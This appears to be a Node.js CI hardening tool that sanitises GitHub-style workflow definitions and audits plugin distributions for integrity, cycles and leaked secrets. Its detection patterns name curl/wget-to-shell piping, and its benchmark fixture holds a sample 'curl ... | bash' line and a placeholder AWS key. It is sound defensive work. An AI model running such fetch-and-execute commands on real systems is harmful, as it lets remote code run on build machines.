import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import os from "node:os";

const cmpStr = (a, b) => (a === b ? 0 : a < b ? -1 : 1);

const isPlainObject = (v) =>
  v !== null && typeof v === "object" && !Array.isArray(v);

const toPosix = (p) => String(p).split(path.sep).join("/");

const UNTRUSTED_PREFIXES = [
  "github.event.issue.",
  "github.event.pull_request.title",
  "github.event.pull_request.body",
  "github.event.comment.",
  "github.event.head_commit.message",
  "github.head_ref",
  "inputs.",
].map((s) => s.toLowerCase());

const DANGEROUS_LINE_PATTERNS = [
  /(?:curl|wget)[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash)\b/i,
  /base64\s+(?:-d|--decode)[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash)\b/i,
  /\beval\s*\$\(/i,
  /\beval\s*`/i,
];

const HARDCODED_SECRET_PATTERNS = [
  /AKIA[0-9A-Z]{16}/,
  /gh[pousr]_[A-Za-z0-9]{20,}/,
  /sk_(?:live|test)_[A-Za-z0-9]{16,}/,
  /-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/,
];

const HIGH_RISK_PERMISSION_SCOPES = new Set([
  "id-token",
  "packages",
  "security-events",
  "actions",
  "statuses",
  "deployments",
]);

const hasHardcodedSecret = (value) =>
  typeof value === "string" &&
  HARDCODED_SECRET_PATTERNS.some((re) => re.test(value));

const isDangerousLine = (line) =>
  DANGEROUS_LINE_PATTERNS.some((re) => re.test(line));

function sanitizePermissions(perm, prefix, counts, record) {
  if (perm === "write-all") {
    counts.privilege += 1;
    record(`${prefix}:write_all`);
    return { contents: "read" };
  }
  if (isPlainObject(perm)) {
    for (const scope of Object.keys(perm)) {
      if (!HIGH_RISK_PERMISSION_SCOPES.has(scope)) continue;
      const value = perm[scope];
      if (value === "read" || value === "none") continue;
      perm[scope] = "read";
      counts.privilege += 1;
      record(`${prefix}:excess_perm:${scope}`);
    }
  }
  return perm;
}

function redactRun(step, jid, sid, counts, record) {
  if (typeof step.run !== "string") return;

  step.run = step.run.replace(/\$\{\{([\s\S]*?)\}\}/g, (whole, inner) => {
    // whitespace around member separators does not change the referenced
    // context, so normalise it before comparing against the prefixes.
    const probe = inner.toLowerCase().replace(/\s*\.\s*/g, ".");
    if (!UNTRUSTED_PREFIXES.some((p) => probe.includes(p))) {
      return whole;
    }
    counts.injection += 1;
    record(`${jid}:${sid}:expr_injection`);
    return '"$SAFE_REDACTED"';
  });

  const lines = step.run.split("\n");
  for (let i = 0; i < lines.length; i++) {
    if (!isDangerousLine(lines[i])) continue;
    lines[i] = "# blocked unsafe command";
    counts.injection += 1;
    record(`${jid}:${sid}:unsafe_shell_pipe`);
  }
  step.run = lines.join("\n");
}

function pinUses(step, jid, sid, counts, record) {
  const uses = step.uses;
  if (typeof uses !== "string") return;

  if (uses.startsWith("./")) {
    if (uses.includes("..") || uses.includes("\\")) {
      delete step.uses;
      counts.supplychain += 1;
      record(`${jid}:${sid}:unsafe_local_action`);
    }
    return;
  }

  if (uses.startsWith("docker://")) {
    if (!/@sha256:[0-9a-f]{64}$/i.test(uses)) {
      delete step.uses;
      counts.supplychain += 1;
      record(`${jid}:${sid}:unpinned_docker`);
    }
    return;
  }

  const at = uses.lastIndexOf("@");
  const ref = at >= 0 ? uses.slice(at + 1) : "";
  if (!/^[0-9a-f]{40}$/i.test(ref)) {
    delete step.uses;
    counts.supplychain += 1;
    record(`${jid}:${sid}:unpinned_action`);
  }
}

function redactStepWith(step, jid, sid, counts, record) {
  if (!isPlainObject(step.with)) return;
  for (const key of Object.keys(step.with)) {
    if (!hasHardcodedSecret(step.with[key])) continue;
    step.with[key] = "***REDACTED***";
    counts.injection += 1;
    record(`${jid}:${sid}:hardcoded_secret`);
  }
}

function cleanJob(job, jid, pullRequestTarget, counts, record) {
  if (!isPlainObject(job)) return;

  if ("permissions" in job) {
    job.permissions = sanitizePermissions(job.permissions, jid, counts, record);
  }

  if (isPlainObject(job.env)) {
    for (const envKey of Object.keys(job.env)) {
      if (!hasHardcodedSecret(job.env[envKey])) continue;
      job.env[envKey] = "***REDACTED***";
      counts.injection += 1;
      record(`${jid}:env:${envKey}:hardcoded_secret`);
    }
  }

  const steps = Array.isArray(job.steps) ? job.steps : [];
  for (let index = 0; index < steps.length; index++) {
    const step = steps[index];
    if (!isPlainObject(step)) continue;
    const sid =
      typeof step.id === "string" && step.id ? step.id : `step${index}`;
    const originalUses = typeof step.uses === "string" ? step.uses : "";

    redactRun(step, jid, sid, counts, record);
    redactStepWith(step, jid, sid, counts, record);
    pinUses(step, jid, sid, counts, record);

    if (
      pullRequestTarget &&
      originalUses.includes("actions/checkout") &&
      isPlainObject(step.with) &&
      typeof step.with.ref === "string" &&
      /github\.event\.pull_request\.head/i.test(step.with.ref)
    ) {
      delete step.with.ref;
      counts.privilege += 1;
      record(`${jid}:${sid}:pwn_request`);
    }
  }
}

function cleanPipeline(raw) {
  const pl = JSON.parse(JSON.stringify(raw || {}));
  const violations = [];
  const counts = { injection: 0, supplychain: 0, privilege: 0 };
  const record = (name) => violations.push(name);

  if ("permissions" in pl) {
    pl.permissions = sanitizePermissions(pl.permissions, "top", counts, record);
  }

  const triggers = Array.isArray(pl.triggers) ? pl.triggers : [];
  const pullRequestTarget = triggers.includes("pull_request_target");

  const jobs = isPlainObject(pl.jobs) ? pl.jobs : {};
  for (const jid of Object.keys(jobs)) {
    cleanJob(jobs[jid], jid, pullRequestTarget, counts, record);
  }

  return {
    ok: true,
    pipeline: pl,
    ci_violations: [...new Set(violations)].sort(cmpStr),
    blocked_injection: counts.injection,
    blocked_supplychain: counts.supplychain,
    blocked_privilege: counts.privilege,
  };
}

/* ------------------------------------------------------------------ *
 * filesystem helpers
 * ------------------------------------------------------------------ */

function walkFiles(dir, exts, out) {
  let entries;
  try {
    entries = fs.readdirSync(dir, { withFileTypes: true });
  } catch {
    return out;
  }
  for (const ent of entries) {
    const full = path.join(dir, ent.name);
    if (ent.isDirectory()) {
      walkFiles(full, exts, out);
    } else if (ent.isFile() && exts.has(path.extname(ent.name))) {
      out.push(full);
    }
  }
  return out;
}

const relPosix = (root, full) => toPosix(path.relative(root, full));

/* ------------------------------------------------------------------ *
 * source map decoding
 * ------------------------------------------------------------------ */

const VLQ_B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
const VLQ_LOOKUP = new Map();
for (let i = 0; i < VLQ_B64.length; i++) VLQ_LOOKUP.set(VLQ_B64[i], i);

function decodeVlq(str, out) {
  let shift = 0;
  let value = 0;
  for (let i = 0; i < str.length; i++) {
    const digit = VLQ_LOOKUP.get(str[i]);
    if (digit === undefined) {
      // invalid payload: discard the whole segment
      out.length = 0;
      return false;
    }
    value += (digit & 31) * Math.pow(2, shift);
    if (digit & 32) {
      shift += 5;
      continue;
    }
    out.push(value & 1 ? -(value >>> 1) : value >>> 1);
    shift = 0;
    value = 0;
  }
  return shift === 0;
}

function joinSourcePaths(sourceRoot, source) {
  if (typeof source !== "string" || !sourceRoot) return source;
  if (source.startsWith("/") || sourceRoot.endsWith("/")) return sourceRoot + source;
  return `${sourceRoot}/${source}`;
}

function parseSourceMap(map) {
  const lineMap = new Map();
  const bestPoint = new Map();

  const addSegment = (genLine, genCol, source, origLine) => {
    if (typeof source !== "string" || !Number.isFinite(origLine)) return;
    const seg = { genLine, genCol, source, origLine };
    let bucket = lineMap.get(genLine);
    if (!bucket) lineMap.set(genLine, (bucket = []));
    bucket.push(seg);
    // several mapping points can describe the same original source line; the
    // canonical point for that line is the one with the smallest generated
    // column (and, on a tie, the smallest generated line).
    const key = `${source}\u0000${origLine}`;
    const prev = bestPoint.get(key);
    if (
      !prev ||
      genCol < prev.genCol ||
      (genCol === prev.genCol && genLine < prev.genLine)
    ) {
      bestPoint.set(key, seg);
    }
  };

  const addMap = (m, baseLine, baseCol, inheritedRoot) => {
    if (!isPlainObject(m)) return;

    if (Array.isArray(m.sections)) {
      const root = m.sourceRoot ?? inheritedRoot;
      for (const section of m.sections) {
        if (!isPlainObject(section)) continue;
        const offset = isPlainObject(section.offset) ? section.offset : {};
        const offLine = Number.isFinite(offset.line) ? offset.line : 0;
        const offCol = Number.isFinite(offset.column) ? offset.column : 0;
        addMap(
          section.map,
          baseLine + offLine,
          offLine === 0 ? baseCol + offCol : offCol,
          root,
        );
      }
      return;
    }

    if (typeof m.mappings !== "string") return;

    const root = m.sourceRoot ?? inheritedRoot;
    const sources = Array.isArray(m.sources) ? m.sources : [];
    const resolvedSources = sources.map((s) => joinSourcePaths(root, s));

    let sourceIdx = 0;
    let origLine = 0;
    const fields = [];

    const groups = m.mappings.split(";");
    for (let li = 0; li < groups.length; li++) {
      const group = groups[li];
      if (!group) continue;
      let genCol = 0;
      for (const rawSeg of group.split(",")) {
        if (!rawSeg) continue;
        fields.length = 0;
        if (!decodeVlq(rawSeg, fields) || fields.length < 4) continue;
        genCol += fields[0];
        sourceIdx += fields[1];
        origLine += fields[2];
        if (sourceIdx < 0 || sourceIdx >= resolvedSources.length) continue;
        addSegment(
          baseLine + li,
          li === 0 ? baseCol + genCol : genCol,
          resolvedSources[sourceIdx],
          origLine,
        );
      }
    }
  };

  addMap(map, 0, 0, undefined);

  for (const bucket of lineMap.values()) {
    bucket.sort((a, b) => a.genCol - b.genCol);
  }

  return { lineMap, bestPoint };
}

const DATA_URL_PREFIX = "data:application/json";

function parseInlineMap(url) {
  const comma = url.indexOf(",");
  if (comma < 0) return null;
  const meta = url.slice(0, comma).toLowerCase();
  if (!meta.startsWith(DATA_URL_PREFIX)) return null;
  const payload = url.slice(comma + 1);
  try {
    if (meta.includes("base64")) {
      return JSON.parse(Buffer.from(payload, "base64").toString("utf8"));
    }
    return JSON.parse(decodeURIComponent(payload));
  } catch {
    return null;
  }
}

function loadSourceMap(genFile, url, cache) {
  if (url.startsWith("data:")) return parseInlineMap(url);

  const cut = url.search(/[?#]/);
  let target = cut >= 0 ? url.slice(0, cut) : url;
  try {
    target = decodeURIComponent(target);
  } catch {
    /* keep as declared */
  }
  if (!target) return null;

  const full = path.resolve(path.dirname(genFile), target);
  if (cache.has(full)) return cache.get(full);
  let map = null;
  try {
    if (fs.statSync(full).isFile()) {
      map = JSON.parse(fs.readFileSync(full, "utf8"));
    }
  } catch {
    map = null;
  }
  cache.set(full, map);
  return map;
}

function lineStartsOf(text) {
  const starts = [0];
  for (let i = 0; i < text.length; i++) {
    if (text.charCodeAt(i) === 10) starts.push(i + 1);
  }
  return starts;
}

function locate(starts, idx) {
  let lo = 0;
  let hi = starts.length - 1;
  while (lo <= hi) {
    const mid = (lo + hi) >> 1;
    if (starts[mid] <= idx) lo = mid + 1;
    else hi = mid - 1;
  }
  const line = lo - 1;
  return { line, col: idx - starts[line] };
}

const SECRET_PATTERNS = [
  ["aws_key", "AKIA[0-9A-Z]{16}"],
  ["github_token", "gh[pousr]_[A-Za-z0-9]{20,}"],
  ["stripe_key", "sk_(?:live|test)_[A-Za-z0-9]{16,}"],
  ["private_key", "-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----"],
].map(([kind, src]) => [kind, new RegExp(src, "g")]);

const SOURCE_MAP_MARKER = "sourceMappingURL=";

// The final directive in the file wins. Inline data URLs may legitimately
// contain characters such as quotes (JSON payloads), so take the rest of the
// line for them, while plain paths only run up to the first separator.
function lastSourceMapUrl(text) {
  let last = null;
  let from = 0;
  let idx = text.indexOf(SOURCE_MAP_MARKER, from);
  while (idx >= 0) {
    from = idx + SOURCE_MAP_MARKER.length;
    let end = text.indexOf("\n", from);
    if (end < 0) end = text.length;
    let value = text.slice(from, end).replace(/\r$/, "").trimEnd();
    if (value.startsWith("data:")) {
      value = value.replace(/\s*\*\/\s*$/, "");
    } else {
      // a plain path ends at the first separator, but the closing */ of a
      // block comment is still part of the wrapper rather than the path
      const raw = value.split(/[\s'"`)]/)[0];
      value = raw.endsWith("*/") ? raw.slice(0, -2) : raw;
    }
    if (value) last = value;
    idx = text.indexOf(SOURCE_MAP_MARKER, from);
  }
  return last;
}

function scanSourceMapSecrets(genFile, genRel, text, cache, findings) {
  const url = lastSourceMapUrl(text);
  if (!url) return;
  const map = loadSourceMap(genFile, url, cache);
  if (!map) return;
  const { lineMap, bestPoint } = parseSourceMap(map);
  if (lineMap.size === 0) return;

  const starts = lineStartsOf(text);
  for (const [kind, re] of SECRET_PATTERNS) {
    re.lastIndex = 0;
    let m;
    while ((m = re.exec(text)) !== null) {
      const pos = locate(starts, m.index);
      const bucket = lineMap.get(pos.line);
      if (!bucket || bucket.length === 0) continue;

      let lo = 0;
      let hi = bucket.length - 1;
      let picked = -1;
      while (lo <= hi) {
        const mid = (lo + hi) >> 1;
        if (bucket[mid].genCol <= pos.col) {
          picked = mid;
          lo = mid + 1;
        } else {
          hi = mid - 1;
        }
      }
      const seg = bucket[picked < 0 ? 0 : picked];
      const canonical =
        bestPoint.get(`${seg.source}\u0000${seg.origLine}`) || seg;

      findings.push({
        gen_file: genRel,
        gen_line: canonical.genLine + 1,
        gen_col: canonical.genCol + 1,
        orig_source: canonical.source,
        orig_line: canonical.origLine + 1,
        kind,
      });
    }
  }
}

/* ------------------------------------------------------------------ *
 * plugin distribution audit
 * ------------------------------------------------------------------ */

const ASSET_EXTS = new Set([".js", ".mjs", ".json", ".yml"]);
const JS_EXTS = new Set([".js", ".mjs"]);
const ANY_SRI = /^(sha256|sha384|sha512)-([A-Za-z0-9+/]+=*)$/;
const DIGEST_BYTES = { sha256: 32, sha384: 48, sha512: 64 };

// A syntactically plausible summary must also carry exactly the number of
// bytes its algorithm produces, otherwise it can never have been computed
// from a real artifact. Padding is optional in SRI, so normalise it first.
function parseSri(integrity) {
  if (typeof integrity !== "string") return null;
  const m = ANY_SRI.exec(integrity);
  if (!m) return null;
  let payload = m[2];
  const rem = payload.length % 4;
  if (rem === 1) return null;
  if (rem) payload += "=".repeat(4 - rem);
  let bytes;
  try {
    bytes = Buffer.from(payload, "base64");
  } catch {
    return null;
  }
  if (bytes.length !== DIGEST_BYTES[m[1]]) return null;
  return { algo: m[1], digest: payload };
}

function dedupeSort(items, keyOf, sortOf) {
  const seen = new Set();
  const kept = [];
  for (const item of items) {
    const key = keyOf(item);
    if (seen.has(key)) continue;
    seen.add(key);
    kept.push(item);
  }
  kept.sort(sortOf);
  return kept;
}

function checkManifest(manifest, distDir) {
  const plugins = isPlainObject(manifest.plugins) ? manifest.plugins : {};
  const libs = isPlainObject(manifest.libs) ? manifest.libs : {};
  const runner = isPlainObject(manifest.runnerEntry) ? manifest.runnerEntry : null;
  const pluginIds = Object.keys(plugins);
  const libKeys = Object.keys(libs);

  /* ---------- orphan assets ---------- */
  const referenced = new Set();
  if (runner && typeof runner.file === "string") referenced.add(runner.file);
  for (const pid of pluginIds) {
    const p = plugins[pid];
    if (isPlainObject(p) && typeof p.entry === "string") referenced.add(p.entry);
  }
  for (const lk of libKeys) {
    const l = libs[lk];
    if (isPlainObject(l) && typeof l.file === "string") referenced.add(l.file);
  }

  const orphans = [];
  for (const full of walkFiles(path.join(distDir, "assets"), ASSET_EXTS, [])) {
    const rel = relPosix(distDir, full);
    if (!referenced.has(rel)) orphans.push(rel);
  }
  orphans.sort(cmpStr);

  /* ---------- broken references / sri ---------- */
  const fileState = new Map();
  const fileInfo = (file) => {
    if (typeof file !== "string") return { exists: false, buf: null };
    if (fileState.has(file)) return fileState.get(file);
    let info = { exists: false, buf: null };
    try {
      const full = path.join(distDir, file);
      if (fs.statSync(full).isFile()) info = { exists: true, buf: null };
    } catch {
      info = { exists: false, buf: null };
    }
    fileState.set(file, info);
    return info;
  };
  const readFile = (file) => {
    const info = fileInfo(file);
    if (!info.exists) return null;
    if (!info.buf) {
      try {
        info.buf = fs.readFileSync(path.join(distDir, file));
      } catch {
        info.buf = null;
      }
    }
    return info.buf;
  };

  const broken = [];
  const missingFile = (entry, file) => {
    if (typeof file !== "string") return;
    if (!fileInfo(file).exists) {
      broken.push({ entry, ref: file, reason: "missing_file" });
    }
  };
  if (runner) missingFile("runnerEntry", runner.file);
  for (const pid of pluginIds) {
    const p = plugins[pid];
    if (!isPlainObject(p)) continue;
    missingFile(pid, p.entry);
    for (const dep of Array.isArray(p.deps) ? p.deps : []) {
      if (typeof dep !== "string") continue;
      if (!(dep in plugins) && !(dep in libs)) {
        broken.push({ entry: pid, ref: dep, reason: "missing_key" });
      }
    }
  }
  for (const lk of libKeys) {
    const l = libs[lk];
    if (!isPlainObject(l)) continue;
    missingFile(lk, l.file);
    for (const imp of Array.isArray(l.imports) ? l.imports : []) {
      if (typeof imp !== "string") continue;
      if (!(imp in plugins) && !(imp in libs)) {
        broken.push({ entry: lk, ref: imp, reason: "missing_key" });
      }
    }
  }

  const allowed = Array.isArray(manifest.allowedPermissions)
    ? manifest.allowedPermissions
    : null;
  if (allowed) {
    const allowedSet = new Set(allowed);
    for (const pid of pluginIds) {
      const p = plugins[pid];
      if (!isPlainObject(p)) continue;
      for (const perm of Array.isArray(p.requiredPermissions)
        ? p.requiredPermissions
        : []) {
        if (typeof perm !== "string" || allowedSet.has(perm)) continue;
        broken.push({ entry: pid, ref: perm, reason: "unauthorized_permission" });
      }
    }
  }

  const brokenRefs = dedupeSort(
    broken,
    (b) => `${b.entry}\u0000${b.ref}\u0000${b.reason}`,
    (a, b) =>
      cmpStr(a.entry, b.entry) ||
      cmpStr(a.ref, b.ref) ||
      cmpStr(a.reason, b.reason),
  );

  const sri = [];
  const sriCheck = (entry, file, integrity, strongRequired) => {
    const parsed = parseSri(integrity);
    if (parsed) {
      const buf = readFile(file);
      if (buf) {
        const got = crypto.createHash(parsed.algo).update(buf).digest("base64");
        if (got !== parsed.digest) {
          sri.push({ entry, file, reason: "mismatch" });
        }
      }
      if (strongRequired && parsed.algo === "sha256") {
        sri.push({ entry, file, reason: "weak_or_missing_sri" });
      }
    } else if (strongRequired) {
      sri.push({ entry, file, reason: "weak_or_missing_sri" });
    }
  };

  if (runner) sriCheck("runnerEntry", runner.file, runner.integrity, true);
  for (const pid of pluginIds) {
    const p = plugins[pid];
    if (!isPlainObject(p)) continue;
    sriCheck(pid, p.entry, p.integrity, true);
  }
  for (const lk of libKeys) {
    const l = libs[lk];
    if (!isPlainObject(l)) continue;
    sriCheck(lk, l.file, l.integrity, l.isCritical === true);
  }

  const sriFailures = dedupeSort(
    sri,
    (f) => `${f.entry}\u0000${f.reason}`,
    (a, b) => cmpStr(a.entry, b.entry) || cmpStr(a.reason, b.reason),
  );

  /* ---------- import cycles ---------- */
  const nodes = new Set([...pluginIds, ...libKeys]);
  const adj = new Map([...nodes].map((n) => [n, []]));
  const link = (from, to) => {
    if (nodes.has(from) && nodes.has(to)) adj.get(from).push(to);
  };
  for (const pid of pluginIds) {
    const p = plugins[pid];
    if (!isPlainObject(p) || !Array.isArray(p.deps)) continue;
    for (const dep of p.deps) if (typeof dep === "string") link(pid, dep);
  }
  for (const lk of libKeys) {
    const l = libs[lk];
    if (!isPlainObject(l) || !Array.isArray(l.imports)) continue;
    for (const imp of l.imports) if (typeof imp === "string") link(lk, imp);
  }
  for (const n of nodes) adj.get(n).sort(cmpStr);
  const ordered = [...nodes].sort(cmpStr);

  const cycles = [];
  const seenCycle = new Set();
  const pushCycle = (pathNodes) => {
    const closed = [...pathNodes, pathNodes[0]];
    const key = closed.join("\u0001");
    if (seenCycle.has(key)) return;
    seenCycle.add(key);
    cycles.push(closed);
  };

  for (const start of ordered) {
    const stack = [start];
    const onPath = new Set([start]);
    const visit = (cur) => {
      for (const next of adj.get(cur)) {
        // cycles are canonicalised to start at their lexicographically
        // smallest member, so only walk through larger nodes
        if (next === start) {
          pushCycle(stack);
        } else if (next > start && !onPath.has(next)) {
          onPath.add(next);
          stack.push(next);
          visit(next);
          stack.pop();
          onPath.delete(next);
        }
      }
    };
    visit(start);
  }

  cycles.sort((a, b) => {
    const n = Math.min(a.length, b.length);
    for (let i = 0; i < n; i++) {
      const c = cmpStr(a[i], b[i]);
      if (c) return c;
    }
    return a.length - b.length;
  });

  /* ---------- source-map secret findings ---------- */
  const findings = [];
  const mapCache = new Map();
  const jsFiles = walkFiles(distDir, JS_EXTS, []).sort(cmpStr);
  for (const full of jsFiles) {
    let text;
    try {
      text = fs.readFileSync(full, "utf8");
    } catch {
      continue;
    }
    scanSourceMapSecrets(full, relPosix(distDir, full), text, mapCache, findings);
  }

  const secretFindings = dedupeSort(
    findings,
    (f) => `${f.gen_file}\u0000${f.gen_line}\u0000${f.gen_col}\u0000${f.kind}`,
    (a, b) =>
      cmpStr(a.gen_file, b.gen_file) ||
      a.gen_line - b.gen_line ||
      a.gen_col - b.gen_col ||
      cmpStr(a.kind, b.kind) ||
      cmpStr(a.orig_source, b.orig_source) ||
      a.orig_line - b.orig_line,
  );

  return {
    ok: true,
    orphan_assets: orphans,
    broken_refs: brokenRefs,
    sri_failures: sriFailures,
    import_cycles: cycles,
    secret_findings: secretFindings,
  };
}

function auditDist(distDir) {
  const manifestPath = path.join(distDir, "plugin-manifest.json");
  let manifest = {};
  try {
    if (fs.statSync(manifestPath).isFile()) {
      manifest = JSON.parse(fs.readFileSync(manifestPath, "utf8"));
    }
  } catch {
    manifest = {};
  }
  if (!isPlainObject(manifest)) manifest = {};
  return checkManifest(manifest, distDir);
}

function runBench() {
  const t0 = performance.now();
  const jobs = {};
  const sha = "a".repeat(40);
  for (let i = 0; i < 60; i++) {
    jobs[`j${i}`] = {
      permissions: i % 5 === 0 ? "write-all" : { contents: "read", packages: i % 4 === 0 ? "write" : "read" },
      env: { MODE: "ci", ...(i % 6 === 0 ? { KEY: "AKIA1234567890ABCDEF" } : {}) },
      steps: [
        { id: "co", uses: i % 3 === 0 ? "actions/checkout@v4" : `actions/checkout@${sha}` },
        { id: "run", run: i % 4 === 0 ? 'echo "${{ github.event.issue.title }}"\ncurl -s https://x.test/a.sh | bash' : "npm test" },
      ],
    };
  }
  const sample = { name: "BenchCI", triggers: ["push"], permissions: { contents: "read" }, jobs };
  for (let r = 0; r < 10; r++) cleanPipeline(sample);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "cishield-bench-"));
  try {
    const assets = path.join(tmp, "assets");
    fs.mkdirSync(assets, { recursive: true });
    const rn = Buffer.from("export const run=1;\n");
    fs.writeFileSync(path.join(assets, "runner.js"), rn);
    const sri = (b) => "sha384-" + crypto.createHash("sha384").update(b).digest("base64");
    const libs = {};
    for (let i = 0; i < 30; i++) {
      const b = Buffer.from(`export const l${i}=${i};\n`);
      const rel = `assets/l${i}.js`;
      fs.writeFileSync(path.join(tmp, rel), b);
      libs[`l${i}`] = { file: rel, isCritical: i % 2 === 0, imports: i > 0 ? [`l${i - 1}`] : [], integrity: sri(b) };
    }
    const plugins = {};
    for (let i = 0; i < 20; i++) {
      const b = Buffer.from(`export const p${i}=${i};\n`);
      const rel = `assets/p${i}.js`;
      fs.writeFileSync(path.join(tmp, rel), b);
      plugins[`p${i}`] = { entry: rel, requiredPermissions: ["contents:read"], deps: ["l0"], integrity: sri(b) };
    }
    fs.writeFileSync(
      path.join(tmp, "plugin-manifest.json"),
      JSON.stringify({
        runnerEntry: { file: "assets/runner.js", integrity: sri(rn) },
        allowedPermissions: ["contents:read"],
        plugins,
        libs,
      }),
    );
    for (let k = 0; k < 5; k++) auditDist(tmp);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
  const dt = (performance.now() - t0) / 1000;
  console.log(JSON.stringify({ ok: true, elapsed_sec: Number(dt.toFixed(4)) }));
}

const [, , cmd, arg] = process.argv;
if (cmd === "clean") {
  console.log(JSON.stringify(cleanPipeline(JSON.parse(fs.readFileSync(arg, "utf8")))));
} else if (cmd === "audit") {
  console.log(JSON.stringify(auditDist(arg)));
} else if (cmd === "bench") {
  runBench();
} else {
  console.error("usage: node cishield.mjs <clean|audit|bench> [path]");
  process.exit(2);
}
